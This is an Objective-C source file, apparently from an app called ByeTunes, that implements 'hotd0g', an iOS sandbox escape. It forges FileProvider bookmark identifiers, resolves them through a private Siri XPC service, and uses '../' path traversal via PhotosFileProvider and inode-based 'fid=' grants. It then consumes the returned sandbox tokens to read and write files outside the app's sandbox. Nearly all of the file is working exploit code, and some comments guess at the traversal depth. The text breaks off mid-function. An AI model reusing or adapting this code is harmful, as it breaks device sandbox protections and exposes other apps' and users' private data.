//
//  Hotd0gShim.m
//  ByeTunes
//
//  hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
//  Copyright (C) 2026 Simon Münch (lostfnm)
//
//  This program is free software: you can redistribute it and/or modify
//  it under the terms of the GNU General Public License as published by
//  the Free Software Foundation, either version 3 of the License, or
//  (at your option) any later version.
//
//  Portions adapted for integration into ByeTunes.
//

#import "Hotd0gShim.h"
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <sys/syscall.h>
#import <sys/mount.h>

// MARK: - C exports from the system

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

@class FPSandboxingURLWrapper;

// MARK: - XPC protocol declarations

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error).
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

// MARK: - Globals

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

// MARK: - Logging

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

// MARK: - Token helpers

static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

// MARK: - Private framework loading

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

// MARK: - Connection

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (gProxy && gConn) {
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES, @"control": @"reused" };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" };
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" };

    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{ L(@"!! INTERRUPTED"); }];
    [gConn setInvalidationHandler:^{ L(@"!! INVALIDATED"); }];
    [gConn resume];

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        L(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
    }];

    __block NSNumber *count = nil;
    __block NSString *cerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) cerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0;
    if (timedOut) {
        L(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"control": @"no reply within 8s", @"error": @"harness control did not reply" };
    }
    L(@"CONTROL getVoiceShortcuts -> count=%@ error=%@", count ?: @"nil", cerr ?: @"none");
    return @{ @"ok": @YES, @"control": count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied") };
}

// MARK: - Filesystem primitives

NSDictionary *hd_status(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) { struct stat ts; if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode); }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"uid": @(exists ? st.st_uid : 0) };
}

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"entries": @[] };
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) continue;
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;
        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isDir = haveStat && S_ISDIR(st.st_mode);
        [out addObject:@{ @"name": name, @"path": full, @"isDir": @(isDir),
                          @"size": @(haveStat ? (unsigned long long)st.st_size : 0) }];
    }
    closedir(d);
    return @{ @"ok": @YES, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) { int e = errno; close(fd); return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) }; }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

// MARK: - Bookmark parsing

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

// MARK: - Bookmark serialization

static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement)
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) { if (err) *err = @"key absent"; return nil; }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0; [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo, newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

// MARK: - Bookmark helpers

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr) *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

// MARK: - Carrier bookmark (for the fp: identifier forge)

static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    static NSData *bm; static NSString *blob, *dom;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        // We need a real iCloud bookmark as a carrier for the blob + domain UUID.
        NSString *e = nil;
        NSData *b = BookmarkFor(@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &e);
        NSData *rec = BMRecordFor(b, 0x2070, NULL);
        NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        NSArray *p = [fpid componentsSeparatedByString:@"/"];
        if (p.count >= 4) { bm = b; blob = p[1]; dom = p[3]; }
    });
    if (!bm) return NO;
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    return YES;
}

// MARK: - Grant via regular bookmark resolution

NSDictionary *hd_grant(NSString *path) {
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue]) return @{ @"ok": @NO, @"stage": @"connect", @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@", before[@"exists"], before[@"readable"], before[@"writable"]);

    NSData *bm = BookmarkFor(path, NULL);
    if (!bm.length) return @{ @"ok": @NO, @"stage": @"bookmark", @"error": @"bookmarkDataWithOptions failed" };

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { xerr = ex.reason; }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0)
        return @{ @"ok": @NO, @"stage": @"timeout", @"error": @"no reply within 8s" };

    if (!scope.length) return @{ @"ok": @NO, @"stage": @"no-token", @"error": xerr ?: @"no scope token" };

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    sandbox_extension_consume((const char *)z.bytes);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@", after[@"readable"], after[@"writable"]);

    return @{ @"ok": @([after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"path": resolved ?: path, @"tokenClass": cls,
              @"before": before, @"after": after };
}

// MARK: - Bookmark resolution helpers

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    if (!gProxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try { scope = [wo valueForKey:@"scope"]; url = [[wo valueForKey:@"url"] path]; }
            @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code, e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

// MARK: - Forged provider probes

static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) { entries = 0; struct dirent *e; while ((e = readdir(d))) { if (strcmp(e->d_name, ".") && strcmp(e->d_name, "..")) entries++; } closedir(d); }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"tokenClass": TokenClass(sc),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0), @"entries": @(entries), @"item": item };
}

// MARK: - PhotosFileProvider path traversal

NSDictionary *hd_photos_grant(NSString *path) {
    if (!gProxy) { NSDictionary *c = hd_connect(); if (![c[@"ok"] boolValue]) return @{ @"ok": @NO, @"error": @"connect failed" }; }

    // PhotosFileProvider's root is /private/var/mobile/Media
    // For paths under Media: use the path relative to Media
    // For paths outside Media (e.g., Containers): use ../../ to escape Media,
    // then the remainder of the path.
    NSString *normalized = path;
    if ([path hasPrefix:@"/private/var/mobile/"])
        normalized = [path substringFromIndex:19]; // strip /private/var/mobile/
    else if ([path hasPrefix:@"/var/mobile/"])
        normalized = [path substringFromIndex:11];

    // If the path is under Media, no traversal needed
    NSString *item;
    if ([normalized hasPrefix:@"Media/"]) {
        item = [normalized substringFromIndex:6]; // strip "Media/"
    } else if ([normalized isEqualToString:@"Media"]) {
        item = @".";
    } else {
        // Path is outside Media (e.g., Containers/Data/Application)
        // From the Media root: ../.. to get to /private/var/mobile, then the rest
        item = [NSString stringWithFormat:@"../../%@", normalized];
    }

    L(@"photos_grant: path=%@ item=%@", path, item);
    NSDictionary *r = ProbeProviderDomainTimeout(@"com.apple.PhotosFileProvider", @"", item, 12);
    if ([r[@"state"] isEqualToString:@"granted"]) {
        return @{ @"ok": @YES, @"path": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"unknown",
                  @"writable": r[@"writable"] ?: @NO };
    }
    // For the specific case of Containers (the README's example: ../../../../Data/Application)
    // The PhotosFileProvider might resolve multiple levels differently.
    // Try with the exact README pattern: it says item = ../../../../Data/Application
    // from the Photos root reaches the Containers tree.
    // Media is at /private/var/mobile/Media. ../../../.. from there is /.
    // So ../../../../Data/Application = /Data/Application... but that's not right either.
    // Actually the PhotosFileProvider may have its own concept of "root" that maps differently.
    // Let's try progressively more traversals.
    if (![r[@"state"] isEqualToString:@"granted"]) {
        for (int levels = 2; levels <= 6; levels++) {
            NSMutableString *traversal = [NSMutableString string];
            for (int i = 0; i < levels; i++) [traversal appendString:@"../"];
            [traversal appendString:normalized];
            r = ProbeProviderDomainTimeout(@"com.apple.PhotosFileProvider", @"", traversal, 8);
            if ([r[@"state"] isEqualToString:@"granted"]) {
                return @{ @"ok": @YES, @"path": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"unknown",
                          @"writable": r[@"writable"] ?: @NO };
            }
            // Stop on "absent" — no point retrying if the provider doesn't exist
            if ([r[@"state"] isEqualToString:@"absent"]) break;
        }
    }
    return @{ @"ok": @NO, @"state": r[@"state"] ?: @"failed", @"error": r[@"error"] ?: @"PhotosFileProvider grant failed" };
}

// MARK: - Inode sweep

static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"elapsed": @0, @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;

    NSMutableArray *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0;
    char buf[PATH_MAX];

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (p) [paths addObject:@{ @"ino": @(ino), @"path": p }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %.2fs", tried, resolved, el);

    // Build the inode map for later use
    NSMutableDictionary *m = [NSMutableDictionary dictionary];
    for (NSDictionary *en in paths) {
        NSString *p = en[@"path"];
        if (!p) continue;
        m[p] = en[@"ino"];
        if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
        else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
    }
    gInoOf = [m copy];
    L(@"inode map: %lu paths", (unsigned long)gInoOf.count);

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"elapsed": @(el), @"paths": paths };
}

// MARK: - LocalStorage fid= grant

static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomainTimeout(@"com.apple.FileProvider.LocalStorage", @"",
                                      [NSString stringWithFormat:@"fid=%llu", ino], 8);
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    if (!gInoOf) hd_inode_sweep(1200000, 10);
    NSNumber *known = gInoOf[path];
    if (known) return known.unsignedLongLongValue;

    NSArray *comps = path.pathComponents;
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:[comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = gInoOf[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
    }
    return curIno;
}

NSDictionary *hd_fid_grant(NSString *path) {
    if (!gProxy) hd_connect();
    if (!gInoOf) hd_inode_sweep(1200000, 10);

    NSNumber *ino = gInoOf[path];
    if (!ino) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0) ino = @(st.st_ino);
    }
    if (!ino) {
        unsigned long long walked = ResolveInodeByWalk(path);
        if (walked) ino = @(walked);
    }
    if (!ino)
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"could not determine inode for this path" };
    NSDictionary *r = ProbeProviderDomainTimeout(@"com.apple.FileProvider.LocalStorage", @"",
                                                  [NSString stringWithFormat:@"fid=%@", ino], 8);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"writable": r[@"writable"] ?: @NO, @"stage": ok ? @"done" : @"refused" };
}

// MARK: - Write operations

long hd_write(NSString *path, unsigned long long offset, NSData *data) {
    const char *p = path.fileSystemRepresentation;
    if (!p || !data.length) return -1;
    int fd = open(p, O_WRONLY | O_CREAT, 0644);
    if (fd < 0) return -1;
    if (offset > 0) lseek(fd, (off_t)offset, SEEK_SET);
    long written = write(fd, data.bytes, data.length);
    close(fd);
    return written;
}

BOOL hd_make_directory(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return NO;
    // Try parent first
    NSString *parent = [path stringByDeletingLastPathComponent];
    if (parent && ![parent isEqualToString:path]) {
        struct stat st;
        if (lstat(parent.fileSystemRepresentation, &st) != 0)
            hd_make_directory(parent);
    }
    return mkdir(p, 0755) == 0 || errno == EEXIST;
}

BOOL hd_remove(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return NO;
    struct stat st;
    if (lstat(p, &st) != 0) return YES; // already gone
